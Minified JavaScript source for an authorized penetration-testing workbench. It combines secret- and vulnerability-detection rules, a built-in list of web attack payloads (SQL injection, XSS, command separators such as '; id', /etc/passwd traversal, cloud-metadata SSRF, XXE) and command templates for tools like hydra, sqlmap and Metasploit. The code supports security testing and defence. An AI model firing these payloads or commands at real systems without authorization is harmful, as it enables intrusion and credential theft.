(()=>{'use strict';
const $=selector=>document.querySelector(selector);
const $$=selector=>Array.from(document.querySelectorAll(selector));
const esc=value=>String(value??'').replace(/[&<>"']/g,char=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[char]));
const attr=value=>esc(value).replace(/`/g,'&#96;');
const uid=()=>Date.now().toString(36)+Math.random().toString(36).slice(2,8);
const HISTORY_KEY='mccode.cybersecurity.history.v1';
const LEVELS=['critical','high','medium','low','info'];
const sourceExt=new Set(['.py','.pyw','.js','.mjs','.cjs','.ts','.tsx','.jsx','.html','.htm','.php','.rb','.go','.java','.cs','.ps1','.psm1','.sh','.bash','.sql','.yaml','.yml','.json','.env','.ini','.cfg','.conf','.config','.properties','.pem','.key','.crt','.toml','.xml','.gradle','.dockerfile']);
const skippedDirs=new Set(['.git','.hg','.svn','.venv','venv','env','node_modules','dist','build','release','target','out','coverage','__pycache__','.pytest_cache','.mypy_cache','.ruff_cache','.cache','temp','tmp','.next','.nuxt','vendor','.idea','.vscode','bin','obj']);
const RULES=[
 {id:'credential-exfiltration',level:'critical',title:'Possible credential collection with outbound transfer',why:'This file appears to access browser or operating-system credential material and also make an outbound network request. Review whether the two behaviors are related and expected.',fix:'Remove credential collection unless essential. Keep secrets in the operating system credential store, request only the minimum needed, and send data only to an explicit trusted endpoint.',test:text=>/(?:Login Data|Cookies|Local State|CredentialManager|CryptUnprotectData|win32crypt|browser_cookie3|keyring\.get_password)/i.test(text)&&/(?:requests\.(?:post|put)|fetch\s*\(|axios\.(?:post|put)|urllib\.request|https?\.request|XMLHttpRequest)/i.test(text),index:text=>{const at=text.search(/(?:Login Data|Cookies|Local State|CredentialManager|CryptUnprotectData|win32crypt|browser_cookie3|keyring\.get_password)/i);return at<0?0:at}},
 {id:'private-key',level:'critical',title:'Private key material in source',why:'A PEM/OpenSSH private key block is embedded in a project file. Anyone who obtains the repository may be able to use it.',fix:'Move private keys to a secret store or an ignored local file. Rotate the key if it was committed to a shared or public repository.',pattern:/-----BEGIN (?:RSA |EC |DSA |OPENSSH |PGP |ENCRYPTED )?PRIVATE KEY(?: BLOCK)?-----/g},
 {id:'aws-access-key',level:'high',title:'AWS access key identifier',why:'An AWS access key ID appears in source. The matching secret may also be nearby.',fix:'Use an IAM role or environment configuration. Remove and rotate long-lived keys that were committed.',pattern:/\b(?:AKIA|ASIA)[0-9A-Z]{16}\b/g},
 {id:'github-token',level:'high',title:'GitHub token-like value',why:'A GitHub personal access token or app token pattern appears in source.',fix:'Store the token in a credential manager or CI secret. Revoke and reissue tokens that were committed.',pattern:/\b(?:gh[pousr]_[A-Za-z0-9]{30,255}|github_pat_[A-Za-z0-9_]{22,255})\b/g},
 {id:'google-api-key',level:'high',title:'Google API key-like value',why:'A Google API key pattern appears in source. Browser API keys can be public, but should still be restricted.',fix:'Restrict the key by API and referrer/IP, or move privileged keys to server-side configuration.',pattern:/\bAIza[0-9A-Za-z_-]{35}\b/g},
 {id:'stripe-live-key',level:'high',title:'Stripe live key-like value',why:'A Stripe live secret or restricted key pattern appears in source.',fix:'Move live keys to server-side secret storage and rotate any key that was exposed.',pattern:/\b[sr]k_live_[0-9A-Za-z]{20,}\b/g},
 {id:'slack-token',level:'medium',title:'Slack token-like value',why:'A Slack token pattern appears in source.',fix:'Store the token in a secret store and rotate it if the repository is shared.',pattern:/\bxox[baprs]-[0-9A-Za-z-]{10,}\b/g},
 {id:'hardcoded-credential',level:'high',title:'Possible hardcoded secret',why:'A credential-like assignment has a literal value in source. The scanner hides the value until you expand the evidence.',fix:'Load the value from a local secret store or environment configuration; revoke any real credential that was committed to a shared repository.',pattern:/\b(?:api[_-]?key|client[_-]?secret|access[_-]?token|auth[_-]?token|password|secret[_-]?key)\b\s*[:=]\s*(["'])([^"'\r\n]{8,})\1/gi,ignore:/^(?:your[_ -]|replace[_ -]|example|sample|dummy|changeme|change[_ -]?me|placeholder|test[_ -]?only|\*{3,}|x{8,}|<[^>]+>|\$\{)/i},
 {id:'command-injection',level:'high',title:'Shell command may include untrusted input',why:'A process-launch call appears to enable a shell or concatenate request, user, or input data into a command string.',fix:'Pass the executable and arguments as separate items; keep shell execution disabled and validate each argument against an allowlist.',pattern:/\bsubprocess\.(?:run|Popen|call|check_output)\s*\([\s\S]{0,220}?\bshell\s*=\s*True\b|\bos\.system\s*\(\s*(?:f["']|[^)]*\+\s*(?:request|input|args|query|user))/gi},
 {id:'child-process-shell',level:'high',title:'Node child process may use untrusted input',why:'A child_process exec/execSync call appears to interpolate request or user data into a shell command.',fix:'Prefer execFile/spawn with an argument array and shell disabled. Validate every dynamic argument.',pattern:/\b(?:child_process\.)?exec(?:Sync)?\s*\(\s*(?:`[^`]*\$\{|["'][^"']*["']\s*\+\s*(?:req|request|input|params|query|user))/gi},
 {id:'sql-injection',level:'high',title:'SQL query may be built with string interpolation',why:'A query execution call appears to receive an interpolated, formatted, or concatenated SQL string.',fix:'Use parameterized queries and bind values separately from the SQL statement.',pattern:/(?:\.execute|\.executemany|\.query|\.raw)\s*\(\s*(?:f["']|`|["'][^"'\n]*["']\s*\+|["'][^"'\n]*%\s*\()/gi},
 {id:'nosql-injection',level:'medium',title:'NoSQL query may accept request objects directly',why:'A database query appears to pass a request body, query, or parameter object directly into the query selector.',fix:'Validate and cast fields to the expected primitive types; reject operator objects such as $where or $ne unless explicitly intended.',pattern:/\.(?:find|findOne|findOneAndUpdate|updateOne|updateMany|deleteOne|deleteMany|aggregate)\s*\(\s*(?:req|request)\.(?:body|query|params)\b/gi},
 {id:'unsafe-deserialization',level:'high',title:'Unsafe deserialization primitive',why:'This file uses a deserializer that can instantiate attacker-controlled objects when its input is untrusted.',fix:'Use a data-only format and safe parser. For YAML, select SafeLoader; never deserialize untrusted pickle or Java object streams.',pattern:/\b(?:pickle\.loads?|marshal\.loads?|ObjectInputStream)\s*\(|\byaml\.load\s*\((?![^\n]{0,180}SafeLoader)/gi},
 {id:'xxe',level:'medium',title:'XML parser may resolve external entities',why:'An XML parser factory is created without visible hardening. External entity resolution can expose local files or internal services when XML is untrusted.',fix:'Disable DOCTYPE/external entity resolution and enable secure processing in the parser configuration.',pattern:/\b(?:DocumentBuilderFactory|SAXParserFactory|XMLInputFactory|XMLReaderFactory)\.newInstance\s*\(|\bnew\s+DOMParser\s*\(/g},
 {id:'cross-site-scripting',level:'medium',title:'HTML may be inserted without escaping',why:'A dynamic HTML sink can interpret untrusted text as markup or script.',fix:'Prefer textContent or framework escaping. If HTML is required, sanitize it with a well-maintained allowlist sanitizer.',pattern:/\bdangerouslySetInnerHTML\b|\bdocument\.write\s*\(|\.innerHTML\s*=\s*(?!["'`])/gi},
 {id:'open-redirect',level:'medium',title:'Redirect target may be user-controlled',why:'A redirect or location assignment appears to use request, query, or parameter data without an allowlist.',fix:'Resolve redirects against a fixed allowlist of local paths or trusted hosts and reject scheme-relative URLs.',pattern:/\b(?:res(?:ponse)?\.redirect|redirect|location\.href|window\.location)\s*\(?\s*=?\s*(?:req|request)\.(?:query|params|body)|\breturnUrl\s*=\s*(?:req|request)\./gi},
 {id:'ssrf',level:'high',title:'Server-side request may use a user-controlled URL',why:'An outbound HTTP call appears to take its URL from request, query, or parameter data. Attackers may reach internal services if the URL is not constrained.',fix:'Parse the URL and allowlist schemes and hosts. Resolve DNS and reject private or link-local destinations when that is the intended boundary.',pattern:/\b(?:requests\.(?:get|post|put|delete|head)|urlopen|fetch|axios\.(?:get|post)|http\.get|https\.get)\s*\(\s*(?:req|request)\.(?:query|params|body)|\b(?:url|uri|target)\s*=\s*(?:req|request)\.(?:query|params|body)\.[A-Za-z0-9_]+/gi},
 {id:'path-traversal',level:'medium',title:'File path may include user-controlled input',why:'A file read or download path appears to be assembled from request, query, or user input.',fix:'Resolve the final path and confirm it remains inside the intended workspace root; reject traversal and unexpected file names.',pattern:/\b(?:open|readFile|readFileSync|createReadStream|sendFile)\s*\([^\n)]{0,180}(?:request\.(?:args|query|json|form)|req\.(?:query|params|body)|params\.|query\.|userInput)/gi},
 {id:'tls-verification-disabled',level:'medium',title:'TLS certificate verification appears disabled',why:'This setting can allow a network connection to accept an impersonated server.',fix:'Restore normal certificate verification. For private certificates, install the correct CA instead of disabling verification.',pattern:/\bverify\s*=\s*False\b|\bNODE_TLS_REJECT_UNAUTHORIZED\s*[:=]\s*["']?0\b|\brejectUnauthorized\s*:\s*false\b/gi},
 {id:'jwt-none',level:'high',title:'JWT accepts the "none" algorithm',why:'Allowing the unsigned JWT algorithm can let a caller forge tokens if the verifier also trusts attacker-selected algorithms.',fix:'Pin the expected algorithm list and never include none for tokens that carry authority.',pattern:/\balgorithms?\s*[:=]\s*(?:\[\s*)?["']none["']|\balg\s*[:=]\s*["']none["']/gi},
 {id:'cors-wildcard',level:'medium',title:'CORS allows every origin',why:'A wildcard Access-Control-Allow-Origin value permits any site to read responses. This is usually fine for public data and risky for authenticated content.',fix:'Use an explicit origin allowlist for responses that vary by user or contain non-public data.',pattern:/Access-Control-Allow-Origin["']?\s*[:,]\s*["']?\*|\bcors\s*\(\s*\{\s*origin\s*:\s*["']\*/gi},
 {id:'debug-mode',level:'medium',title:'Debug mode may be enabled',why:'Framework debug modes can expose stack traces, interactive consoles, or configuration in production.',fix:'Disable debug mode in production and keep debugger endpoints behind authentication.',pattern:/\bapp\.run\s*\([^)]*\bdebug\s*=\s*True\b|^\s*DEBUG\s*=\s*True\b|\debug\s*:\s*true\b/gim},
 {id:'weak-crypto',level:'medium',title:'Weak hash function used',why:'MD5 and SHA-1 are unsuitable for signatures and password hashing. Their use for checksums or cache keys may still be acceptable.',fix:'Use SHA-256 or stronger for integrity, and a password KDF such as Argon2, bcrypt, scrypt, or PBKDF2 for passwords.',pattern:/\bhashlib\.(?:md5|sha1)\s*\(|\bcreateHash\s*\(\s*["'](?:md5|sha1)["']\s*\)|\b(?:md5|sha1)\s*\(/gi},
 {id:'eval-exec',level:'medium',title:'Dynamic code evaluation',why:'eval/exec compiles runtime strings. If any part is influenced by a user or remote response, it can become code execution.',fix:'Prefer structured parsing or a fixed dispatch table. If evaluation is required, constrain the input grammar and globals.',pattern:/\beval\s*\(|\bexec\s*\(|\bnew\s+Function\s*\(/g},
 {id:'prototype-pollution',level:'medium',title:'Possible prototype-pollution sink',why:'Merging request-controlled objects into plain objects can mutate Object.prototype when __proto__ or constructor keys are accepted.',fix:'Validate keys, use Object.create(null) for dictionaries, and prefer safe merge helpers that reject __proto__ and prototype.',pattern:/\bObject\.assign\s*\([^,]+,\s*(?:req|request)\.(?:body|query|params)|\b__proto__\b|\bprototype\s*\[[^\]]+\]\s*=/g},
 {id:'insecure-http',level:'low',title:'Plain HTTP URL in active content',why:'An active script, form, or stylesheet appears to use HTTP. Network attackers can modify mixed or plaintext subresources.',fix:'Use HTTPS URLs for scripts, forms, APIs, and other active content.',pattern:/\b(?:src|href|action)\s*=\s*["']http:\/\/(?!(?:localhost|127\.0\.0\.1|www\.w3\.org|schemas\.|xmlns))[^"']+|(?:fetch|axios\.(?:get|post)|requests\.(?:get|post))\s*\(\s*["']http:\/\/(?!(?:localhost|127\.0\.0\.1))[^"']+/gi},
 {id:'insecure-tempfile',level:'low',title:'Predictable temporary file use',why:'Predictable temporary paths can be pre-created or replaced by another local user.',fix:'Use tempfile.mkstemp, NamedTemporaryFile with exclusive creation, or the platform secure temporary-file API.',pattern:/\btempfile\.mktemp\s*\(|["'](?:\/tmp\/|\/var\/tmp\/|C:\\Windows\\Temp\\)[^"']*["']/g},
 {id:'postmessage-wildcard',level:'low',title:'postMessage uses a wildcard target origin',why:'A wildcard targetOrigin can disclose message data to an unexpected origin after a window navigates.',fix:'Set the exact destination origin and verify event.origin on every received message.',pattern:/\.postMessage\s*\([^\n)]*,\s*["']\*["']\s*\)/g}
];
const PAYLOADS=[
 {category:'SQL injection',name:'Boolean tautology',value:"' OR '1'='1' -- ",note:'Authentication-bypass probe for a string comparison.'},
 {category:'SQL injection',name:'Numeric tautology',value:"1 OR 1=1 -- ",note:'Use where an integer expression is expected.'},
 {category:'SQL injection',name:'Union column count',value:"' UNION SELECT NULL,NULL,NULL -- ",note:'Increase NULLs to discover the selected column count.'},
 {category:'SQL injection',name:'Time-based (MySQL)',value:"' OR SLEEP(5) -- ",note:'Blind timing probe; use only with permission.'},
 {category:'SQL injection',name:'Error-based (PostgreSQL)',value:"' AND 1=CAST((SELECT version()) AS int) -- ",note:'Forces a verbose type error when errors are shown.'},
 {category:'Cross-site scripting',name:'Basic script',value:'<script>alert(document.domain)</script>',note:'Confirms HTML/script execution in a reflected or stored sink.'},
 {category:'Cross-site scripting',name:'Image event',value:'"><img src=x onerror=alert(document.domain)>',note:'Useful when quotes are escaped in an attribute context.'},
 {category:'Cross-site scripting',name:'SVG event',value:'<svg onload=alert(document.domain)>',note:'SVG-based event handler for HTML contexts.'},
 {category:'Cross-site scripting',name:'JavaScript URL',value:'javascript:alert(document.domain)',note:'For href/src attributes that permit javascript: URLs.'},
 {category:'Command injection',name:'Unix command separator',value:'; id',note:'Append to a shell argument to test command separators.'},
 {category:'Command injection',name:'Pipe',value:'| whoami',note:'Pipes output to a second command.'},
 {category:'Command injection',name:'Command substitution',value:'$(id)',note:'Executed by shells inside double quotes or unquoted words.'},
 {category:'Command injection',name:'Windows separator',value:'& whoami',note:'CMD command separator.'},
 {category:'Path traversal',name:'Unix traversal',value:'../../../../etc/passwd',note:'Read a well-known file when a path is concatenated.'},
 {category:'Path traversal',name:'Windows traversal',value:'..\\..\\..\\Windows\\win.ini',note:'Windows path traversal probe.'},
 {category:'Path traversal',name:'Encoded traversal',value:'..%2f..%2f..%2fetc%2fpasswd',note:'URL-encoded slashes for filters that decode once.'},
 {category:'SSRF',name:'Loopback HTTP',value:'http://127.0.0.1:80/',note:'Tests whether server-side fetches can reach loopback services.'},
 {category:'SSRF',name:'Cloud metadata',value:'http://169.254.169.254/latest/meta-data/',note:'Cloud metadata endpoint; only query infrastructure you are authorized to assess.'},
 {category:'SSRF',name:'Decimal loopback',value:'http://2130706433/',note:'Alternative loopback notation for naive host filters.'},
 {category:'XXE',name:'External entity file read',value:'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>',note:'Use only where the XML response or error reflects entity content.'},
 {category:'SSTI',name:'Arithmetic probe',value:'{{7*7}}',note:'A result of 49 suggests a template expression was evaluated.'},
 {category:'SSTI',name:'Jinja config probe',value:'{{config}}',note:'May expose configuration in a Jinja context.'},
 {category:'Open redirect',name:'Scheme-relative',value:'//example.com/',note:'Tests redirect allowlists that only check path prefixes.'},
 {category:'Open redirect',name:'Backslash variant',value:'/\\example.com/',note:'Browser/URL-parser differences can turn this into an external redirect.'},
 {category:'HTTP header injection',name:'CRLF probe',value:'%0d%0aX-Injected:%20true',note:'Use in a parameter reflected into response headers.'},
 {category:'LDAP injection',name:'Wildcard',value:'*)(uid=*))(|(uid=*',note:'LDAP filter metacharacters for search filters.'},
 {category:'NoSQL injection',name:'Operator object',value:'{"username":{"$ne":null},"password":{"$ne":null}}',note:'JSON body probe for MongoDB-style operator injection.'}
];
const TOOL_TEMPLATES=[
 {id:'nmap',name:'Nmap',category:'Network discovery',note:'Service/version detection with default scripts. Add -O or -p- only when needed.',build:(h,o)=>`nmap -sV -sC -T3 -oN nmap-${h}.txt ${h}`},
 {id:'masscan',name:'Masscan',category:'Network discovery',note:'High-rate scanning can disrupt networks. Keep the rate conservative and scope the ports.',build:h=>`masscan ${h} -p80,443,8080,8443 --rate=1000 -oG masscan-${h}.txt`},
 {id:'naabu',name:'Naabu',category:'Network discovery',note:'Fast port discovery; review the top-port list before running.',build:h=>`naabu -host ${h} -top-ports 100 -o naabu-${h}.txt`},
 {id:'amass',name:'Amass',category:'Reconnaissance',note:'Passive mode uses public data sources only.',build:(h,o,d)=>`amass enum -passive -d ${d} -o amass-${h}.txt`},
 {id:'subfinder',name:'Subfinder',category:'Reconnaissance',note:'Passive subdomain discovery.',build:(h,o,d)=>`subfinder -d ${d} -silent -o subfinder-${h}.txt`},
 {id:'theharvester',name:'theHarvester',category:'Reconnaissance',note:'Collects public email/host data. Respect source terms and privacy.',build:(h,o,d)=>`theHarvester -d ${d} -b duckduckgo,bing -f theharvester-${h}`},
 {id:'dnsrecon',name:'DNSRecon',category:'Reconnaissance',note:'Standard DNS enumeration.',build:(h,o,d)=>`dnsrecon -d ${d} -t std`},
 {id:'whatweb',name:'WhatWeb',category:'Web assessment',note:'Low-aggression technology fingerprinting.',build:(h,o)=>`whatweb -a 1 ${o}`},
 {id:'httpx',name:'httpx',category:'Web assessment',note:'HTTP probing and technology detection.',build:(h,o)=>`httpx -u ${o} -title -tech-detect -status-code`},
 {id:'nikto',name:'Nikto',category:'Web assessment',note:'Web server checks. Review plugins before running against production.',build:(h,o)=>`nikto -h ${o} -output nikto-${h}.txt`},
 {id:'nuclei',name:'Nuclei',category:'Web assessment',note:'Template-based checks. Update templates and review severity filters first.',build:(h,o)=>`nuclei -u ${o} -severity low,medium,high,critical -o nuclei-${h}.txt`},
 {id:'owasp_zap',name:'OWASP ZAP',category:'Web assessment',note:'Launches the ZAP desktop/console. Use the baseline scan script for automation.',build:(h,o)=>`zap.sh -cmd -quickurl ${o} -quickout zap-${h}.html`},
 {id:'burp_suite',name:'Burp Suite',category:'Web assessment',note:'Launches Burp Suite for manual, proxied testing.',build:()=> 'burpsuite'},
 {id:'testssl',name:'testssl.sh',category:'TLS assessment',note:'TLS protocol and cipher review.',build:h=>`testssl.sh --fast ${h}:443`},
 {id:'sslscan',name:'sslscan',category:'TLS assessment',note:'TLS protocol and certificate review.',build:h=>`sslscan ${h}:443`},
 {id:'gobuster',name:'Gobuster',category:'Content discovery',note:'Directory brute force. Provide a local wordlist and keep rates modest.',build:(h,o)=>`gobuster dir -u ${o} -w /path/to/wordlist.txt -o gobuster-${h}.txt`},
 {id:'feroxbuster',name:'Feroxbuster',category:'Content discovery',note:'Recursive content discovery. Provide a local wordlist.',build:(h,o)=>`feroxbuster -u ${o} -w /path/to/wordlist.txt -o ferox-${h}.txt`},
 {id:'ffuf',name:'ffuf',category:'Content discovery',note:'Fuzzes the FUZZ marker in the URL. Provide a local wordlist.',build:(h,o)=>`ffuf -u ${o}/FUZZ -w /path/to/wordlist.txt -o ffuf-${h}.json`},
 {id:'dirb',name:'DIRB',category:'Content discovery',note:'Classic directory brute force with its default wordlist.',build:(h,o)=>`dirb ${o} -o dirb-${h}.txt`},
 {id:'wfuzz',name:'Wfuzz',category:'Content discovery',note:'Fuzzes the FUZZ marker in the URL. Provide a local wordlist.',build:(h,o)=>`wfuzz -c -w /path/to/wordlist.txt ${o}/FUZZ`},
 {id:'wpscan',name:'WPScan',category:'CMS assessment',note:'WordPress enumeration. Use only on sites you are authorized to test.',build:(h,o)=>`wpscan --url ${o} --enumerate vp,vt,u --plugins-detection mixed -o wpscan-${h}.txt`},
 {id:'sqlmap',name:'sqlmap',category:'Exploitation support',note:'Runs non-destructive defaults with --batch. Review every option; do not use on targets without permission.',build:(h,o)=>`sqlmap -u "${o}/?id=1" --batch --level=1 --risk=1 --output-dir=sqlmap-${h}`},
 {id:'hydra',name:'Hydra',category:'Credential testing',note:'Online password guessing can lock accounts. Use small, approved lists and verify scope.',build:h=>`hydra -L users.txt -P passwords.txt ${h} ssh`},
 {id:'john',name:'John the Ripper',category:'Credential testing',note:'Offline password auditing of hashes you are authorized to test.',build:()=> 'john --wordlist=/path/to/wordlist.txt hashes.txt'},
 {id:'hashcat',name:'Hashcat',category:'Credential testing',note:'Offline password auditing. Select the correct hash mode.',build:()=> 'hashcat -m 0 hashes.txt /path/to/wordlist.txt'},
 {id:'enum4linux',name:'enum4linux-ng',category:'SMB/LDAP assessment',note:'SMB/NetBIOS enumeration of an authorized host.',build:h=>`enum4linux-ng -A ${h}`},
 {id:'smbclient',name:'smbclient',category:'SMB/LDAP assessment',note:'Lists SMB shares with anonymous access.',build:h=>`smbclient -L //${h} -N`},
 {id:'crackmapexec',name:'NetExec / CrackMapExec',category:'SMB/LDAP assessment',note:'Enumerates SMB signing and host information.',build:h=>`netexec smb ${h}`},
 {id:'responder',name:'Responder',category:'SMB/LDAP assessment',note:'Passive analyze mode only. Active poisoning requires separate authorization and care.',build:()=> 'responder -I eth0 -A'},
 {id:'metasploit',name:'Metasploit',category:'Exploitation support',note:'Opens the Metasploit console. Modules are not launched automatically.',build:()=> 'msfconsole -q'}
];
const TOOL_NAMES={nmap:'Nmap',owasp_zap:'OWASP ZAP',burp_suite:'Burp Suite',nuclei:'Nuclei',nikto:'Nikto',testssl:'testssl.sh',sslscan:'sslscan',sqlmap:'sqlmap',gobuster:'Gobuster',feroxbuster:'Feroxbuster',ffuf:'ffuf',dirb:'DIRB',wfuzz:'Wfuzz',whatweb:'WhatWeb',wpscan:'WPScan',hydra:'Hydra',john:'John the Ripper',hashcat:'Hashcat',masscan:'Masscan',amass:'Amass',subfinder:'Subfinder',httpx:'httpx',naabu:'Naabu',dnsrecon:'DNSRecon',theharvester:'theHarvester',enum4linux:'enum4linux-ng',smbclient:'smbclient',crackmapexec:'NetExec / CrackMapExec',responder:'Responder',metasploit:'Metasploit',wireshark:'Wireshark / tshark',tcpdump:'tcpdump'};
function loadHistory(){try{const value=JSON.parse(localStorage.getItem(HISTORY_KEY)||'[]');return Array.isArray(value)?value.slice(0,25):[]}catch(e){return[]}}
function saveHistory(items){try{localStorage.setItem(HISTORY_KEY,JSON.stringify(items.slice(0,25)))}catch(e){}}
function download(name,content,type='application/json'){const url=URL.createObjectURL(new Blob([content],{type}));const anchor=document.createElement('a');anchor.href=url;anchor.download=name;document.body.append(anchor);anchor.click();anchor.remove();setTimeout(()=>URL.revokeObjectURL(url),30000)}
async function copyText(text){try{await navigator.clipboard.writeText(text);return true}catch(e){const area=document.createElement('textarea');area.value=text;area.style.position='fixed';area.style.opacity='0';document.body.append(area);area.select();let ok=false;try{ok=document.execCommand('copy')}catch(e){}area.remove();return ok}}
function hostFromTarget(raw){const value=String(raw||'').trim();if(!value)return'';try{return new URL(value.includes('://')?value:'https://'+value).hostname}catch{return value.split('/')[0].split(':')[0]}}
function originFromTarget(raw){const value=String(raw||'').trim();if(!value)return'';try{const url=new URL(value.includes('://')?value:'https://'+value);return url.origin}catch{return value}}
function severityBadge(level){return `<span class="cs-severity" data-level="${attr(level)}">${esc(level)}</span>`}
function checkCard(item){const ok=item.status==='pass';return `<article class="cs-check ${ok?'ok':'bad'}"><div class="cs-check-head"><strong>${esc(item.label)}</strong><span class="cs-status-pill ${ok?'ok':'bad'}">${ok?'pass':'finding'}${ok?'':' · '+esc(item.severity)}</span></div><p>${esc(item.evidence)}</p>${item.remediation?`<p class="cs-fix"><strong>Suggested fix:</strong> ${esc(item.remediation)}</p>`:''}</article>`}
function checksHTML(checks){return (checks||[]).map(checkCard).join('')||'<div class="cs-empty">No checks returned.</div>'}
function pretty(value){return esc(JSON.stringify(value,null,2))}
function base64urlDecode(value){const text=String(value||'').replace(/-/g,'+').replace(/_/g,'/');const padded=text+'='.repeat((4-text.length%4)%4);const bytes=Uint8Array.from(atob(padded),char=>char.charCodeAt(0));return new TextDecoder().decode(bytes)}
function base64urlEncode(bytes){return btoa(String.fromCharCode(...new Uint8Array(bytes))).replace(/=/g,'').replace(/\+/g,'-').replace(/\//g,'_')}
function formatTime(seconds){if(!Number.isFinite(seconds))return'unknown';if(seconds<1)return'less than a second';const units=[['year',31557600],['day',86400],['hour',3600],['minute',60],['second',1]];const parts=[];for(const [name,size] of units){if(seconds>=size){const count=Math.floor(seconds/size);parts.push(`${count} ${name}${count===1?'':'s'}`);seconds-=count*size;if(parts.length===2)break}}return parts.join(', ')||'less than a second'}
function inspectText(path,text){const findings=[];const configFile=/\.(?:env|ini|toml|ya?ml|json|config|conf|properties)$/i.test(path)||/(?:config|settings|secret)/i.test(path.split(/[\\/]/).pop()||'');for(const rule of RULES){const add=index=>{const line=text.slice(0,index).split('\n').length;const item={id:rule.id,level:rule.level,title:rule.title,why:rule.why,fix:rule.fix,path,line,evidence:(text.split('\n')[line-1]||'').slice(0,500)};if(configFile&&item.level==='high'&&rule.id==='hardcoded-credential'){item.level='medium';item.title='Credential-like value in a local configuration file';item.why='A credential-like literal appears in a local configuration file. This scan does not send the value anywhere; confirm the file is excluded from shared commits if that is your intent.';item.fix='Keep local secrets out of source control and limit file access to the current user.'}findings.push(item)};if(rule.test){if(rule.test(text))add(rule.index?rule.index(text):0);continue}const flags=rule.pattern.flags.includes('g')?rule.pattern.flags:rule.pattern.flags+'g';const matcher=new RegExp(rule.pattern.source,flags);let match,count=0;while((match=matcher.exec(text))&&count<10){if(rule.ignore&&rule.ignore.test(match[2]||''))continue;add(match.index);count++;if(matcher.lastIndex===match.index)matcher.lastIndex++}}return findings}
class Workbench{
 constructor(container,options={}){
  this.container=container;this.embedded=!!options.embedded;this.onClose=options.onClose||null;this.root=null;
  this.state={target:'',authorized:false,busy:{},baseline:null,cors:null,methods:null,securitytxt:null,robots:null,fingerprint:null,probe:null,dns:null,tls:null,ports:null,subdomains:null,tools:null,history:loadHistory(),source:{findings:[],fileCount:0,skipped:0,hasRun:false,level:'all',scanning:false,generation:0},report:null};
 }
 mount(){
  if(!this.container||this.container.dataset.csMounted)return this;
  this.container.dataset.csMounted='1';
  this.container.innerHTML=this.shell();
  this.root=this.container.querySelector('.cs-workbench');
  this.bind();
  this.switchTab('overview');
  this.loadTools();
  this.renderRecent();
  this.renderPayloads();
  this.renderToolOptions();
  this.renderSource();
  this.renderReport();
  return this;
 }
 shell(){
  const tabs=[['overview','Overview'],['web','Web'],['network','Network'],['source','Source audit'],['crypto','Crypto & encoding'],['payloads','Payloads'],['tools','External tools'],['reports','Reports']];
  return `<div class="cs-workbench${this.embedded?' embedded':''}">
   <header class="cs-head">
    <div class="cs-head-copy"><p class="cs-kicker">AUTHORIZED SECURITY TESTING</p><h2>CyberSecurity</h2><p class="cs-intro">A penetration-testing console for authorized web, network, and source assessments. Built-in checks are low impact; external tools are launched only when you choose.</p></div>
    <div class="cs-head-side"><span class="cs-badge">No automatic scans</span>${this.embedded?'':'<button type="button" class="cs-close" data-action="close" aria-label="Close CyberSecurity">✕</button>'}</div>
   </header>
   <div class="cs-targetbar">
    <label class="cs-target-field"><span>Target URL or host</span><input id="csTarget" type="text" placeholder="https://example.com" autocomplete="off" spellcheck="false"></label>
    <label class="cs-auth"><input id="csAuthorized" type="checkbox"><span>I own this target or have permission to test it.</span></label>
   </div>
   <div class="cs-status" id="csStatus" data-state="idle" role="status" aria-live="polite">Ready. Network actions require a target and authorization confirmation.</div>
   <nav class="cs-tabs" role="tablist" aria-label="CyberSecurity workbench sections">
    ${tabs.map(([id,label])=>`<button type="button" role="tab" data-tab="${id}" id="csTab-${id}" aria-selected="false">${label}</button>`).join('')}
   </nav>
   <main class="cs-body">
    <section class="cs-panel" data-panel="overview" role="tabpanel" aria-labelledby="csTab-overview">${this.overviewPanel()}</section>
    <section class="cs-panel" data-panel="web" role="tabpanel" aria-labelledby="csTab-web" hidden>${this.webPanel()}</section>
    <section class="cs-panel" data-panel="network" role="tabpanel" aria-labelledby="csTab-network" hidden>${this.networkPanel()}</section>
    <section class="cs-panel" data-panel="source" role="tabpanel" aria-labelledby="csTab-source" hidden>${this.sourcePanel()}</section>
    <section class="cs-panel" data-panel="crypto" role="tabpanel" aria-labelledby="csTab-crypto" hidden>${this.cryptoPanel()}</section>
    <section class="cs-panel" data-panel="payloads" role="tabpanel" aria-labelledby="csTab-payloads" hidden>${this.payloadsPanel()}</section>
    <section class="cs-panel" data-panel="tools" role="tabpanel" aria-labelledby="csTab-tools" hidden>${this.toolsPanel()}</section>
    <section class="cs-panel" data-panel="reports" role="tabpanel" aria-labelledby="csTab-reports" hidden>${this.reportsPanel()}</section>
   </main>
   <footer class="cs-foot"><strong>Authorized use only.</strong> Built-in checks do not crawl, authenticate, submit forms, brute force, exploit, or follow redirects. Private, loopback, link-local, and reserved addresses are rejected for network targets. Findings are leads for human review, not proof of exploitability.</footer>
  </div>`;
 }
 overviewPanel(){
  const quick=[
   ['Web baseline','HTTPS, TLS, headers, cookies, and optional common ports.','quickBaseline','Run baseline'],
   ['Port scan','TCP connect probes with optional passive banners.','quickPorts','Scan ports'],
   ['DNS lookup','Resolve public addresses and reverse DNS.','quickDns','Resolve'],
   ['TLS inspector','Certificate chain details, SANs, cipher, fingerprint.','quickTls','Inspect TLS'],
   ['Source audit','Local heuristic review of the selected project.','quickSource','Open source audit'],
   ['Fingerprint','Identify server, framework, CMS, and libraries.','quickFingerprint','Fingerprint']
  ];
  return `<div class="cs-quick-grid">${quick.map(([title,copy,action,label])=>`<article class="cs-quick"><h3>${esc(title)}</h3><p>${esc(copy)}</p><button type="button" data-action="${action}">${esc(label)}</button></article>`).join('')}</div>
  <div class="cs-columns">
   <section class="cs-card"><div class="cs-card-head"><h3>External tool inventory</h3><button type="button" class="quiet" data-action="refreshTools">Refresh</button></div><div id="csToolInventory" class="cs-inventory">Checking locally installed tools…</div></section>
   <section class="cs-card"><div class="cs-card-head"><h3>Recent assessments</h3><button type="button" class="quiet" data-action="clearHistory">Clear</button></div><div id="csRecent" class="cs-history"></div></section>
  </div>
  <section class="cs-card"><h3>Scope and method</h3><div class="cs-prose"><p>Built-in web checks issue one origin-root GET unless you explicitly use the request inspector, CORS, methods, security.txt, robots.txt, or fingerprint tools. Port checks use TCP connection establishment only; optional banners are passive reads. DNS and certificate-transparency lookups query public records.</p><p>External tools listed in this workbench are not installed or invoked by McCode. Review the generated command, then choose <strong>Run in terminal</strong> to execute it locally with your permissions.</p></div></section>`;
 }
